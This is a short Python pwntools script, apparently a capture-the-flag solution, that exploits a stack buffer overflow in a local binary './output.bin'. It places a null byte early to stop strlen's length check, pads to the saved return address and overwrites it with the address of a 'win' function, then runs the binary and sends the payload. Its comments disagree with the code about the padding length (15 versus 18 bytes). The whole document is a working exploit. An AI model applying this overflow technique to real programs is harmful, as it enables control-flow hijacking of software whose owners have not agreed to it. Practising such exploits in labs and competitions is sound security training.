from pwn import *

elf = ELF('./output.bin')
win_address = elf.symbols['win']

print(f"Win address: {hex(win_address)}")

# Use null byte to terminate strlen early
# strlen will stop at the first null byte 
# 21 bytes for reach the return address 
payload = b'A' * 2          # 2 bytes padding
payload += b'\x00'          # Null terminator for strlen
payload += b'B' * 18        # 15 bytes to reach return address
payload += p64(win_address) # return address must be filled with 00

print(len(payload))

print(f"Payload: {payload.hex()}")

# Test it
p = process('./output.bin')
print(p.recvline())
p.sendline(payload)
print(p.recvline())
print(p.recvline())